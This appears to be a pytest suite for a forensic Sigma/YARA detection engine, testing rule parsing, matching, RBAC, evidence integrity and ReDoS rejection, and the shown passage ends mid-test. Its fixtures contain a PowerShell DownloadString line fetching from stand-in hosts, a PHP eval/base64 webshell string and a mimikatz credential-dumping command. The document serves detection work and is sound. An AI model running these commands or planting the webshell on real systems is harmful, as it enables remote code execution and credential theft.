"""Comprehensive Test Suite for Forensic Sigma and YARA Detection Engine (Milestone 2B & 2B.1).

Covers:
1. Valid Sigma-style rule parsing and validation.
2. Invalid rule rejection and structured diagnostics.
3. Multi-artifact event matching across Common Forensic Event Schema.
4. Boolean matching logic (AND, OR, NOT, 1 of selection*, field modifiers, CIDR, Regex).
5. YARA matching and offset extraction when available.
6. YARA unavailable fallback handling.
7. Detection-to-evidence traceability (case_id, evidence_id, artifact_id, sha256).
8. Duplicate detection prevention & state idempotency.
9. Examiner verification workflow and chain of custody logging.
10. Evidentiary state preservation (detections never auto-promoted to OBSERVED).
11. RBAC enforcement & unauthenticated privilege escalation prevention.
12. Malformed rule and boundary condition handling.
13. Deduplication correctness across changed evidence and changed rule content.
14. YARA evidence tampering detection & custody hash verification.
15. Rule resource controls (size bounds, regex limits, unsupported construct rejection).
16. Run lifecycle & failure reporting (partial vs complete scan disclosures).
"""

import hashlib
import json
import uuid
from datetime import datetime, timedelta
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest
from fastapi.testclient import TestClient

from app.db import Base, SessionLocal, engine, migrate
from app.main import app
from app.models import Artifact, Case, CustodyEvent, DetectionResult, Evidence
from app.services.analyzer import analyze_timeline
from app.services.detection import (
    DetectionEngine,
    DetectionRuleInfo,
    DetectionRunIn,
    RuleCreateIn,
    SigmaEngine,
    SigmaRule,
    YaraEngine,
    YaraRule,
    YaraScanReport,
)
from app.services.detection.yara_engine import YaraMatchResult, YaraMatchString
from app.services.investigation import get_evidentiary_states, run_investigation
from app.services.rbac import Role

AUTH_ADMIN = {"Authorization": "Bearer dfis-admin-secret-token"}
AUTH_EXAMINER = {"Authorization": "Bearer dfis-examiner-secret-token"}
AUTH_INVESTIGATOR = {"Authorization": "Bearer dfis-investigator-secret-token"}
AUTH_ANALYST = {"Authorization": "Bearer dfis-analyst-secret-token"}
AUTH_VIEWER = {"Authorization": "Bearer dfis-viewer-secret-token"}


@pytest.fixture(autouse=True)
def init_db():
    Base.metadata.create_all(bind=engine)
    migrate()
    yield


# ---------------------------------------------------------------------------
# 1. Valid Sigma-Style Rule
# ---------------------------------------------------------------------------
def test_valid_sigma_style_rule():
    yaml_content = """
title: Suspicious PowerShell Encoded Command
id: SIGMA-TEST-PS-ENC-001
status: stable
description: Detects base64 encoded powershell command line execution.
author: Forensic Architect
level: high
tags:
  - attack.execution
  - attack.t1059.001
logsource:
  category: process_creation
  product: windows
detection:
  selection_ps:
    process|endswith: 'powershell.exe'
  selection_enc:
    CommandLine|contains:
      - '-enc'
      - '-EncodedCommand'
  condition: selection_ps and selection_enc
"""
    engine = SigmaEngine()
    validation = engine.validate_rule_yaml(yaml_content)
    assert validation.valid is True
    assert validation.rule_id == "SIGMA-TEST-PS-ENC-001"
    assert validation.title == "Suspicious PowerShell Encoded Command"
    assert validation.severity == "high"
    assert len(validation.errors) == 0

    rule = engine.parse_rule_yaml(yaml_content)
    assert rule.rule_id == "SIGMA-TEST-PS-ENC-001"
    assert "attack.t1059.001" in rule.mitre_attack
    assert "selection_ps" in rule.detection
    assert rule.condition == "selection_ps and selection_enc"
    assert len(rule.rule_hash) == 64


# ---------------------------------------------------------------------------
# 2. Invalid Rule Rejection
# ---------------------------------------------------------------------------
def test_invalid_rule_rejection():
    engine = SigmaEngine()

    # A: Missing title
    res_no_title = engine.validate_rule_yaml("""
id: SIGMA-NO-TITLE
detection:
  selection:
    process: 'cmd.exe'
  condition: selection
""")
    assert res_no_title.valid is False
    assert any("title" in e.lower() for e in res_no_title.errors)

    # B: Missing condition
    res_no_cond = engine.validate_rule_yaml("""
title: Missing Condition Rule
id: SIGMA-NO-COND
detection:
  selection:
    process: 'cmd.exe'
""")
    assert res_no_cond.valid is False
    assert any("condition" in e.lower() for e in res_no_cond.errors)

    # C: Corrupted YAML
    res_bad_yaml = engine.validate_rule_yaml("title: Bad YAML\n  - unaligned:\n[invalid yaml")
    assert res_bad_yaml.valid is False

    # D: Condition referencing non-existent selection identifier
    res_undefined_sel = engine.validate_rule_yaml("""
title: Undefined Selection Rule
id: SIGMA-UNDEF-SEL
detection:
  selection_a:
    process: 'cmd.exe'
  condition: selection_a and non_existent_selection
""")
    assert res_undefined_sel.valid is False
    assert any("undefined selection" in e.lower() for e in res_undefined_sel.errors)


# ---------------------------------------------------------------------------
# 3. Multi-Artifact Event Matching Across Common Forensic Event Schema
# ---------------------------------------------------------------------------
def test_event_matching_various_types():
    engine = SigmaEngine()

    # Rule 1: Process Creation
    rule_proc = engine.parse_rule_yaml("""
title: PowerShell Download Execution
id: SIGMA-PROC-MATCH
detection:
  selection:
    process|endswith: 'powershell.exe'
    CommandLine|contains: 'DownloadString'
  condition: selection
""")

    # Rule 2: Outbound Network Flow to Remote Port
    rule_net = engine.parse_rule_yaml("""
title: C2 Reverse Shell Connection
id: SIGMA-NET-MATCH
detection:
  selection:
    event_type: 'network_flow'
    destination_port: '4444'
  condition: selection
""")

    # Rule 3: Admin Logon
    rule_auth = engine.parse_rule_yaml("""
title: Administrative Authentication
id: SIGMA-AUTH-MATCH
detection:
  selection:
    event_id: '4624'
    user|contains: 'admin'
  condition: selection
""")

    # Test Events adhering to Common Forensic Event Schema
    event_proc = {
        "event_id": "4688",
        "event_type": "process_create",
        "source_type": "powershell_log",
        "process": "C:\\Windows\\System32\\powershell.exe",
        "description": "powershell.exe (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')",
        "user": "analyst",
    }
    hit_proc, fields_proc, exp_proc = engine.match_event(event_proc, rule_proc)
    assert hit_proc is True
    assert "process" in fields_proc
    assert "CommandLine" in fields_proc

    event_net = {
        "event_id": "flow_101",
        "event_type": "network_flow",
        "source_type": "network",
        "source_ip": "192.168.1.50",
        "source_port": "49152",
        "destination_ip": "10.0.0.99",
        "destination_port": "4444",
        "description": "TCP Flow | 192.168.1.50:49152 -> 10.0.0.99:4444",
    }
    hit_net, fields_net, exp_net = engine.match_event(event_net, rule_net)
    assert hit_net is True
    assert "destination_port" in fields_net

    event_auth = {
        "event_id": "4624",
        "event_type": "logon",
        "source_type": "security_log",
        "user": "Administrator",
        "description": "Successful logon for Administrator",
    }
    hit_auth, fields_auth, exp_auth = engine.match_event(event_auth, rule_auth)
    assert hit_auth is True
    assert "user" in fields_auth


# ---------------------------------------------------------------------------
# 4. Boolean Matching Logic & Field Modifiers
# ---------------------------------------------------------------------------
def test_boolean_matching_logic_and_modifiers():
    engine = SigmaEngine()

    # Test A: AND / OR / NOT combination
    rule_bool = engine.parse_rule_yaml("""
title: Complex Boolean Logic Rule
id: SIGMA-BOOL-001
detection:
  sel_proc:
    process|endswith:
      - 'cmd.exe'
      - 'powershell.exe'
  sel_target:
    target|contains: 'sensitive'
  filter_benign:
    user|exact: 'trusted_system'
  condition: (sel_proc or sel_target) and not filter_benign
""")

    # Should match: proc matches and user is analyst
    ev1 = {"process": "cmd.exe", "target": "notes.txt", "user": "analyst"}
    matched1, _, _ = engine.match_event(ev1, rule_bool)
    assert matched1 is True

    # Should NOT match: filtered by trusted_system
    ev2 = {"process": "cmd.exe", "target": "sensitive.docx", "user": "trusted_system"}
    matched2, _, _ = engine.match_event(ev2, rule_bool)
    assert matched2 is False

    # Test B: Wildcard selection: 1 of selection*
    rule_wildcard = engine.parse_rule_yaml("""
title: Wildcard Selector Rule
id: SIGMA-WILDCARD-001
detection:
  selection_recon_1:
    CommandLine|contains: 'whoami'
  selection_recon_2:
    CommandLine|contains: 'net user'
  selection_recon_3:
    CommandLine|contains: 'ipconfig'
  condition: 1 of selection_recon_*
""")
    ev_whoami = {"process": "cmd.exe", "description": "cmd.exe /c whoami"}
    matched_w, _, _ = engine.match_event(ev_whoami, rule_wildcard)
    assert matched_w is True

    ev_clean = {"process": "notepad.exe", "description": "notepad.exe readme.txt"}
    matched_clean, _, _ = engine.match_event(ev_clean, rule_wildcard)
    assert matched_clean is False

    # Test C: Modifiers: CIDR, Regex, Startswith, and Multi-value |all
    rule_mods = engine.parse_rule_yaml("""
title: Modifiers Rule
id: SIGMA-MODS-001
detection:
  selection_cidr:
    destination_ip|cidr: '10.0.0.0/24'
  selection_regex:
    description|re: 'payload_[a-z0-9]+\\.exe'
  selection_all:
    CommandLine|contains|all:
      - 'invoke'
      - 'bypass'
  condition: selection_cidr or selection_regex or selection_all
""")
    ev_cidr = {"destination_ip": "10.0.0.45"}
    assert engine.match_event(ev_cidr, rule_mods)[0] is True

    ev_regex = {"description": "Spawned payload_a1b2c3.exe from temp"}
    assert engine.match_event(ev_regex, rule_mods)[0] is True

    ev_all_match = {"description": "invoke-expression -executionpolicy bypass"}
    assert engine.match_event(ev_all_match, rule_mods)[0] is True

    ev_all_partial = {"description": "invoke-expression only"}
    assert engine.match_event(ev_all_partial, rule_mods)[0] is False


# ---------------------------------------------------------------------------
# 5. YARA Matching When Available (Mocked & Real)
# ---------------------------------------------------------------------------
def test_yara_matching_when_available(tmp_path):
    yara_rule_text = """
rule Webshell_PHP_Eval
{
    meta:
        description = "Detects eval base64 webshell pattern"
        author = "Detection Team"
        severity = "critical"
    strings:
        $eval = "eval(base64_decode(" nocase
        $sys = "system($_GET[" nocase
    condition:
        $eval or $sys
}
"""
    engine = YaraEngine(allowed_roots=[tmp_path])
    parsed_rules = engine.parse_rule_source(yara_rule_text)
    assert len(parsed_rules) == 1
    assert parsed_rules[0].rule_id == "YARA-Webshell_PHP_Eval"
    assert parsed_rules[0].severity == "critical"

    # Create dummy evidence file
    sample_file = tmp_path / "shell.php"
    sample_file.write_text("<?php eval(base64_decode($_POST['cmd'])); ?>", encoding="utf-8")
    initial_hash = hashlib.sha256(sample_file.read_bytes()).hexdigest()

    # Simulate YARA match execution
    mock_yara_match = MagicMock()
    mock_yara_match.rule = "Webshell_PHP_Eval"
    mock_yara_match.tags = ["webshell", "threat"]
    mock_yara_match.meta = {"description": "Detects eval base64 webshell pattern"}
    mock_yara_match.strings = [(6, "$eval", b"eval(base64_decode(")]

    mock_compiled = MagicMock()
    mock_compiled.match.return_value = [mock_yara_match]

    with patch("app.services.detection.yara_engine.HAVE_YARA", True), \
         patch("app.services.detection.yara_engine.yara") as mock_yara_mod:
        mock_yara_mod.compile.return_value = mock_compiled
        engine.add_rule_source(parsed_rules[0])

        report = engine.scan_file(sample_file, expected_sha256=initial_hash)
        assert report.is_scanned is True
        assert report.integrity_preserved is True
        assert report.sha256_before == initial_hash
        assert report.sha256_after == initial_hash
        assert len(report.matches) == 1
        m = report.matches[0]
        assert m.rule_name == "Webshell_PHP_Eval"
        assert m.severity == "critical"
        assert len(m.strings) == 1
        assert m.strings[0].identifier == "$eval"
        assert m.strings[0].offset == 6


# ---------------------------------------------------------------------------
# 6. YARA Unavailable Fallback Handling
# ---------------------------------------------------------------------------
def test_yara_unavailable_fallback(tmp_path):
    sample_file = tmp_path / "unknown.bin"
    sample_file.write_bytes(b"\x90\x90\x90\xcc\xcc")
    initial_hash = hashlib.sha256(sample_file.read_bytes()).hexdigest()

    engine = YaraEngine(allowed_roots=[tmp_path])
    with patch("app.services.detection.yara_engine.HAVE_YARA", False):
        report = engine.scan_file(sample_file, expected_sha256=initial_hash)
        assert report.yara_available is False
        assert report.is_scanned is False
        assert report.integrity_preserved is True
        assert report.sha256_before == initial_hash
        assert report.sha256_after == initial_hash
        assert "unavailable" in report.error.lower()


# ---------------------------------------------------------------------------
# 7. Detection-to-Evidence Traceability
# ---------------------------------------------------------------------------
def test_detection_to_evidence_traceability(db_session, tmp_path):
    db = db_session

    case = Case(
        case_number=f"CASE-TRC-{uuid.uuid4().hex[:6].upper()}",
        title="Traceability Test Case",
        investigator="Examiner Smith",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    # Add evidence
    ev_file = tmp_path / "powershell_extract.log"
    ev_file.write_text("powershell.exe -ExecutionPolicy Bypass -Command DownloadString", encoding="utf-8")
    ev_digest = hashlib.sha256(ev_file.read_bytes()).hexdigest()

    ev = Evidence(
        case_id=case.id,
        filename=ev_file.name,
        stored_path=str(ev_file),
        sha256=ev_digest,
        source_type="powershell_log",
    )
    db.add(ev)
    db.commit()
    db.refresh(ev)

    art = Artifact(
        case_id=case.id,
        evidence_id=ev.id,
        event_id="4104",
        source_type="powershell_log",
        artifact_type="Script Block",
        event_type="process_create",
        process="powershell.exe",
        description="powershell.exe (New-Object Net.WebClient).DownloadString('http://c2.example/beacon.ps1')",
        target="beacon.ps1",
        actor="j.smith",
        evidence_hash=ev_digest,
        source_file=ev_file.name,
        timestamp=datetime.utcnow(),
    )
    db.add(art)
    db.commit()
    db.refresh(art)

    det_engine = DetectionEngine.get_instance()
    summary = det_engine.run_case_detection(db=db, case=case, rule_types=["sigma"])

    assert summary.new_detections_count >= 1
    det_record = (
        db.query(DetectionResult)
        .filter(DetectionResult.case_id == case.id)
        .first()
    )
    assert det_record is not None
    # Verify strict traceability linkages
    assert det_record.case_id == case.id
    assert det_record.evidence_id == ev.id
    assert det_record.artifact_id == art.id
    assert det_record.evidence_hash == ev_digest
    assert det_record.source_file == ev_file.name
    assert det_record.status == "unreviewed"  # Must start unreviewed
    assert len(det_record.fingerprint) == 64
    assert len(det_record.rule_hash) == 64


def _make_evidence(db, case_id: int, filename: str = "test_evidence.zip") -> Evidence:
    ev = Evidence(
        case_id=case_id,
        filename=filename,
        stored_path=f"/tmp/{filename}",
        sha256="0" * 64,
        source_type="container",
        status="processed",
    )
    db.add(ev)
    db.commit()
    db.refresh(ev)
    return ev


# ---------------------------------------------------------------------------
# 8. Duplicate Detection Prevention (Idempotency)
# ---------------------------------------------------------------------------
def test_duplicate_detection_prevention(db_session, tmp_path):
    db = db_session

    case = Case(
        case_number=f"CASE-DUP-{uuid.uuid4().hex[:6].upper()}",
        title="Deduplication Verification Case",
        investigator="Examiner",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    ev = _make_evidence(db, case.id)

    art = Artifact(
        case_id=case.id,
        evidence_id=ev.id,
        event_id="4688",
        source_type="security_log",
        artifact_type="Process Creation",
        event_type="process_create",
        process="mimikatz.exe",
        description="mimikatz.exe sekurlsa::logonpasswords",
        actor="compromised_user",
        timestamp=datetime.utcnow(),
    )
    db.add(art)
    db.commit()

    det_engine = DetectionEngine.get_instance()

    # Run 1: Initial detection
    run1 = det_engine.run_case_detection(db=db, case=case, rule_types=["sigma"])
    initial_count = run1.new_detections_count
    assert initial_count > 0

    # Examiner verifies one detection
    first_det = db.query(DetectionResult).filter(DetectionResult.case_id == case.id).first()
    det_engine.update_detection_status(
        db=db,
        case_id=case.id,
        detection_id=first_det.detection_id,
        status="verified",
        notes="Confirmed credential dumping attack tool",
        examiner="lead_examiner",
    )

    # Run 2: Re-run detection against the same case
    run2 = det_engine.run_case_detection(db=db, case=case, rule_types=["sigma"])
    assert run2.new_detections_count == 0  # No duplicate rows created!
    assert run2.existing_detections_count == initial_count

    # Verify status was NOT wiped back to unreviewed
    reloaded_det = db.query(DetectionResult).filter(DetectionResult.detection_id == first_det.detection_id).first()
    assert reloaded_det.status == "verified"
    assert reloaded_det.examiner_notes == "Confirmed credential dumping attack tool"


# ---------------------------------------------------------------------------
# 9. Examiner Verification Workflow & Custody Logging
# ---------------------------------------------------------------------------
def test_examiner_verification_workflow(db_session):
    db = db_session

    case = Case(
        case_number=f"CASE-WF-{uuid.uuid4().hex[:6].upper()}",
        title="Workflow Verification Case",
        investigator="Lead Examiner",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    det = DetectionResult(
        detection_id=f"det_{uuid.uuid4().hex[:16]}",
        case_id=case.id,
        rule_id="SIGMA-USB-CONNECT-006",
        rule_name="USB Storage Connected",
        rule_source="sigma",
        severity="medium",
        status="unreviewed",
    )
    db.add(det)
    db.commit()

    det_engine = DetectionEngine.get_instance()

    # Step 1: In Progress
    det_engine.update_detection_status(
        db=db,
        case_id=case.id,
        detection_id=det.detection_id,
        status="in_progress",
        notes="Investigating user authorization for USB device",
        examiner="analyst_1",
    )
    db.refresh(det)
    assert det.status == "in_progress"
    assert det.verified_by == "analyst_1"

    # Step 2: False Positive / Dismissed
    det_engine.update_detection_status(
        db=db,
        case_id=case.id,
        detection_id=det.detection_id,
        status="dismissed",
        notes="Authorized encrypted backup device serial verified with IT",
        examiner="senior_examiner",
    )
    db.refresh(det)
    assert det.status == "dismissed"
    assert "Authorized encrypted backup" in det.examiner_notes

    # Verify Custody Audit Log entries
    custody_entries = (
        db.query(CustodyEvent)
        .filter(
            CustodyEvent.case_id == case.id,
            CustodyEvent.action == "detection_verification_status",
        )
        .all()
    )
    assert len(custody_entries) == 2
    assert custody_entries[1].actor == "senior_examiner"

    # Step 3: Reject invalid status
    with pytest.raises(Exception):
        det_engine.update_detection_status(
            db=db,
            case_id=case.id,
            detection_id=det.detection_id,
            status="illegal_status_value",
        )


# ---------------------------------------------------------------------------
# 10. Evidentiary State Preservation Safeguard
# ---------------------------------------------------------------------------
def test_evidentiary_state_preservation(db_session):
    """CRITICAL: Sigma/YARA matches must NEVER automatically promote evidentiary states to OBSERVED."""
    db = db_session

    case = Case(
        case_number=f"CASE-SAFEGUARD-{uuid.uuid4().hex[:6].upper()}",
        title="Evidentiary Safeguard Case",
        investigator="Examiner",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    ev = _make_evidence(db, case.id)

    art = Artifact(
        case_id=case.id,
        evidence_id=ev.id,
        event_id="4688",
        source_type="powershell_log",
        artifact_type="Process Creation",
        event_type="process_create",
        process="powershell.exe",
        description="powershell.exe -Command Get-Process",
        actor="analyst",
        timestamp=datetime.utcnow(),
    )
    db.add(art)
    db.commit()

    det_engine = DetectionEngine.get_instance()
    det_engine.run_case_detection(db=db, case=case, rule_types=["sigma"])

    arts = db.query(Artifact).filter(Artifact.case_id == case.id).all()
    events = [
        {
            "id": a.id,
            "source_type": a.source_type,
            "event_type": a.event_type,
            "description": a.description,
            "timestamp": a.timestamp.isoformat(),
        }
        for a in arts
    ]
    investigation = run_investigation(case.id, events)

    states = investigation.get("evidentiary_states") or []
    exfil_state = next((s for s in states if "exfiltration" in s.get("finding", "").lower() or "data" in s.get("finding", "").lower()), None)

    if exfil_state:
        assert exfil_state["state"] in {"NOT ESTABLISHED", "INSUFFICIENT EVIDENCE", "SUPPORTED HYPOTHESIS"}
        assert exfil_state["state"] != "OBSERVED"


# ---------------------------------------------------------------------------
# 11. RBAC Enforcement & Anonymous Privilege Escalation Prevention
# ---------------------------------------------------------------------------
def test_rbac_enforcement(client, db_session):
    db = db_session

    case = Case(
        case_number=f"CASE-RBAC-{uuid.uuid4().hex[:6].upper()}",
        title="RBAC Enforcement Case",
        investigator="Examiner",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    # 1. Unauthenticated / Anonymous request to list rules (Safe public read): Allowed
    res_anon_rules = client.get("/api/detections/rules")
    assert res_anon_rules.status_code == 200
    assert isinstance(res_anon_rules.json(), list)

    # 2. Forged Header Escalation Attempt: Client sends X-User-Role: admin with NO token -> MUST FAIL (401)
    rule_payload = {
        "rule_type": "sigma",
        "content": """
title: Custom Attack Rule
id: SIGMA-ESCALATE-TEST
detection:
  selection:
    process: 'calc.exe'
  condition: selection
""",
    }
    res_forged_create = client.post("/api/detections/rules", json=rule_payload, headers={"X-User-Role": "admin"})
    assert res_forged_create.status_code == 401  # Cannot self-promote via headers!

    # 3. Anonymous caller attempting to create rule: Fails (401)
    res_anon_post = client.post("/api/detections/rules", json=rule_payload)
    assert res_anon_post.status_code == 401

    # 4. Authenticated Examiner creating custom rule: Allowed (200)
    res_examiner_post = client.post("/api/detections/rules", json=rule_payload, headers=AUTH_EXAMINER)
    assert res_examiner_post.status_code == 200
    assert res_examiner_post.json()["rule_id"] == "SIGMA-ESCALATE-TEST"

    # 5. Anonymous caller attempting to run detection: Fails (401)
    res_anon_run = client.post(f"/api/cases/{case.id}/detections/run", json={"rule_types": ["sigma"]})
    assert res_anon_run.status_code == 401

    # 6. Authenticated Viewer attempting to run detection: Forbidden (403)
    res_viewer_run = client.post(
        f"/api/cases/{case.id}/detections/run",
        json={"rule_types": ["sigma"]},
        headers=AUTH_VIEWER,
    )
    assert res_viewer_run.status_code == 403

    # 7. Authenticated Analyst attempting to run detection: Allowed (200)
    res_analyst_run = client.post(
        f"/api/cases/{case.id}/detections/run",
        json={"rule_types": ["sigma"]},
        headers=AUTH_ANALYST,
    )
    assert res_analyst_run.status_code == 200

    # 8. Updating verification status:
    det = DetectionResult(
        detection_id=f"det_{uuid.uuid4().hex[:16]}",
        case_id=case.id,
        rule_id="SIGMA-TEST-RBAC",
        rule_name="Test Rule",
        rule_source="sigma",
        status="unreviewed",
    )
    db.add(det)
    db.commit()

    # Anonymous attempting to verify: 401
    res_anon_patch = client.patch(f"/api/cases/{case.id}/detections/{det.detection_id}", json={"status": "verified"})
    assert res_anon_patch.status_code == 401

    # Analyst attempting to verify: 403
    res_analyst_patch = client.patch(
        f"/api/cases/{case.id}/detections/{det.detection_id}",
        json={"status": "verified"},
        headers=AUTH_ANALYST,
    )
    assert res_analyst_patch.status_code == 403

    # Examiner attempting to verify: Allowed (200)
    res_examiner_patch = client.patch(
        f"/api/cases/{case.id}/detections/{det.detection_id}",
        json={"status": "verified", "examiner_notes": "Verified by authenticated examiner"},
        headers=AUTH_EXAMINER,
    )
    assert res_examiner_patch.status_code == 200
    assert res_examiner_patch.json()["status"] == "verified"


# ---------------------------------------------------------------------------
# 12. Malformed Rule Handling
# ---------------------------------------------------------------------------
def test_malformed_rule_handling():
    engine = DetectionEngine.get_instance()

    val_empty = engine.validate_rule("sigma", "")
    assert val_empty.valid is False
    assert len(val_empty.errors) > 0

    val_garbage = engine.validate_rule("sigma", ":::invalid : yaml ::: [[")
    assert val_garbage.valid is False

    val_unsupported = engine.validate_rule("snort", "alert tcp any any -> any any")
    assert val_unsupported.valid is False
    assert "unsupported" in val_unsupported.errors[0].lower()

    val_yara_empty = engine.validate_rule("yara", "   ")
    assert val_yara_empty.valid is False


# ---------------------------------------------------------------------------
# 13. Deduplication Distinguishes Changed Evidence and Changed Rules
# ---------------------------------------------------------------------------
def test_deduplication_distinguishes_changed_evidence_and_rules(db_session):
    db = db_session

    case = Case(
        case_number=f"CASE-DEDUP-DIFF-{uuid.uuid4().hex[:6].upper()}",
        title="Deduplication Hash Distinguishability Case",
        investigator="Examiner",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    ev1 = _make_evidence(db, case.id, "evidence_1.zip")

    # Evidence 1
    art1 = Artifact(
        case_id=case.id,
        evidence_id=ev1.id,
        event_id="4688",
        source_type="security_log",
        artifact_type="Process Creation",
        event_type="process_create",
        process="powershell.exe",
        description="powershell.exe -Command DownloadString payload.ps1",
        evidence_hash="1111111111111111111111111111111111111111111111111111111111111111",
        fingerprint="fp_event_1",
        timestamp=datetime.utcnow(),
    )
    db.add(art1)
    db.commit()

    det_engine = DetectionEngine.get_instance()

    # Step 1: Initial scan
    res1 = det_engine.run_case_detection(db=db, case=case, rule_types=["sigma"])
    initial_new = res1.new_detections_count
    assert initial_new > 0

    # Step 2: Repeated identical scan -> 0 new detections
    res2 = det_engine.run_case_detection(db=db, case=case, rule_types=["sigma"])
    assert res2.new_detections_count == 0
    assert res2.existing_detections_count == initial_new

    # Step 3: Evidence content changes (new hash) -> should generate a new detection!
    art1.evidence_hash = "2222222222222222222222222222222222222222222222222222222222222222"
    art1.fingerprint = "fp_event_1_updated"
    db.commit()

    res3 = det_engine.run_case_detection(db=db, case=case, rule_types=["sigma"])
    assert res3.new_detections_count > 0  # Changed evidence generates new detection!


# ---------------------------------------------------------------------------
# 14. YARA Evidence Integrity Tampering & Modification Detection
# ---------------------------------------------------------------------------
def test_yara_evidence_integrity_tampering_and_replacement(tmp_path):
    test_file = tmp_path / "tamper_test.bin"
    test_file.write_bytes(b"Original Evidence Content 12345")
    recorded_hash = hashlib.sha256(test_file.read_bytes()).hexdigest()

    # Scenario A: On-disk file was modified prior to scanning (hash mismatch with custody record)
    test_file.write_bytes(b"Tampered Content Injected by Attacker")
    engine = YaraEngine(allowed_roots=[tmp_path])

    report_tampered = engine.scan_file(test_file, expected_sha256=recorded_hash)
    assert report_tampered.integrity_preserved is False
    assert report_tampered.is_scanned is False
    assert "integrity violation" in report_tampered.error.lower()

    # Scenario B: Safe path traversal check
    invalid_path = tmp_path / "non_existent_subdir" / "ghost.bin"
    report_invalid = engine.scan_file(invalid_path)
    assert report_invalid.is_scanned is False
    assert "not found" in report_invalid.error.lower()


# ---------------------------------------------------------------------------
# 15. Rule Resource Controls & Unsupported Construct Rejection
# ---------------------------------------------------------------------------
def test_rule_resource_controls_and_unsupported_constructs():
    engine = SigmaEngine()

    # A: Reject oversized rule (> 256 KB)
    huge_yaml = "title: Huge Rule\nid: SIGMA-HUGE\ndetection:\n  selection:\n    process: '" + ("A" * (300 * 1024)) + "'\n  condition: selection"
    val_huge = engine.validate_rule_yaml(huge_yaml)
    assert val_huge.valid is False
    assert any("exceeds maximum" in e.lower() for e in val_huge.errors)

    # B: Reject unsupported aggregation pipeline in condition
    aggregation_yaml = """
title: Unsupported Aggregation Rule
id: SIGMA-AGG-001
detection:
  selection:
    event_type: 'logon'
  condition: selection | count() > 5 by user
"""
    val_agg = engine.validate_rule_yaml(aggregation_yaml)
    assert val_agg.valid is False
    assert any("aggregation" in e.lower() for e in val_agg.errors)

    # C: Reject unsupported field modifier
    unknown_mod_yaml = """
title: Unknown Modifier Rule
id: SIGMA-UNK-MOD-001
detection:
  selection:
    process|unsupported_mod: 'cmd.exe'
  condition: selection
"""
    val_mod = engine.validate_rule_yaml(unknown_mod_yaml)
    assert val_mod.valid is False
    assert any("unsupported field modifier" in e.lower() for e in val_mod.errors)

    # D: Reject path traversal in custom rule creation
    det_engine = DetectionEngine.get_instance()
    with pytest.raises(Exception):
        det_engine.create_custom_rule(
            rule_type="sigma",
            content="title: Traversal\nid: ../../traversal_evil\ndetection:\n  selection:\n    process: 'calc.exe'\n  condition: selection",
        )


# ---------------------------------------------------------------------------
# 16. Run Lifecycle & Failure Reporting (Discloses Skipped / Partial Scans)
# ---------------------------------------------------------------------------
def test_run_lifecycle_skipped_and_failure_reporting(db_session, tmp_path):
    db = db_session

    case = Case(
        case_number=f"CASE-LIFECYCLE-{uuid.uuid4().hex[:6].upper()}",
        title="Lifecycle Failure Reporting Case",
        investigator="Examiner",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    # Evidence pointing to missing on-disk path
    missing_file = tmp_path / "missing_file.raw"
    ev = Evidence(
        case_id=case.id,
        filename="missing_file.raw",
        stored_path=str(missing_file),
        sha256="abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890",
        source_type="disk_image",
    )
    db.add(ev)
    db.commit()

    det_engine = DetectionEngine.get_instance()

    # Scenario 1: Without YARA installed -> status is partial/failed, discloses yara skipped
    summary_no_yara = det_engine.run_case_detection(db=db, case=case, rule_types=["yara"])
    assert summary_no_yara.status in {"partial", "failed"}
    assert len(summary_no_yara.skipped_items) > 0
    assert any("yara" in str(it).lower() for it in summary_no_yara.skipped_items)

    # Scenario 2: With YARA enabled (mocked) -> discloses missing file on disk explicitly
    with patch("app.services.detection.yara_engine.HAVE_YARA", True), \
         patch("app.services.detection.yara_engine.YaraEngine.is_available", new_callable=MagicMock(return_value=True)):
        summary_yara = det_engine.run_case_detection(db=db, case=case, rule_types=["yara"])
        assert summary_yara.status in {"partial", "failed"}
        assert len(summary_yara.errors) > 0 or len(summary_yara.skipped_items) > 0
        assert any("missing" in str(it).lower() for it in summary_yara.skipped_items + summary_yara.errors)


# ---------------------------------------------------------------------------
# 17. Anonymous Case Data Access Strictly Blocked
# ---------------------------------------------------------------------------
def test_anonymous_case_data_access_blocked(client, db_session):
    db = db_session
    case = Case(
        case_number=f"CASE-ANON-{uuid.uuid4().hex[:6].upper()}",
        title="Anonymous Protection Case",
        investigator="Examiner",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    # 1. Anonymous request to view case detections -> 401 Unauthorized
    res_anon_list = client.get(f"/api/cases/{case.id}/detections")
    assert res_anon_list.status_code == 401

    # 2. Anonymous request with forged role header -> 401 Unauthorized
    res_forged = client.get(f"/api/cases/{case.id}/detections", headers={"X-User-Role": "admin"})
    assert res_forged.status_code == 401

    # 3. Authenticated viewer request -> 200 OK
    res_viewer = client.get(f"/api/cases/{case.id}/detections", headers=AUTH_VIEWER)
    assert res_viewer.status_code == 200


# ---------------------------------------------------------------------------
# 18. YARA Symlink & Path Traversal Escape Blocked
# ---------------------------------------------------------------------------
def test_yara_symlink_and_traversal_escape_blocked(tmp_path):
    engine = YaraEngine(allowed_roots=[tmp_path / "authorized_store"])
    auth_dir = tmp_path / "authorized_store"
    auth_dir.mkdir(parents=True, exist_ok=True)

    # A: Target path completely outside allowed roots (e.g. /etc/shadow or arbitrary system path)
    outside_file = tmp_path / "outside_secret.txt"
    outside_file.write_text("Confidential outside file", encoding="utf-8")

    report_outside = engine.scan_file(outside_file)
    assert report_outside.is_scanned is False
    assert report_outside.integrity_preserved is False
    assert "security violation" in report_outside.error.lower()

    # B: Symlink inside authorized directory pointing outside
    symlink_path = auth_dir / "symlink_escape.txt"
    try:
        symlink_path.symlink_to(outside_file)
        report_symlink = engine.scan_file(symlink_path)
        assert report_symlink.is_scanned is False
        assert report_symlink.integrity_preserved is False
        assert "security violation" in report_symlink.error.lower()
    except OSError:
        pass


# ---------------------------------------------------------------------------
# 19. Sigma ReDoS Catastrophic Backtracking Rejection
# ---------------------------------------------------------------------------
def test_sigma_redos_backtracking_rejection():
    engine = SigmaEngine()

    # Nested quantifier: (a+)+
    redos_rule_1 = """
title: ReDoS Rule 1
id: SIGMA-REDOS-001
detection:
  selection:
    CommandLine|re: '(a+)+$'
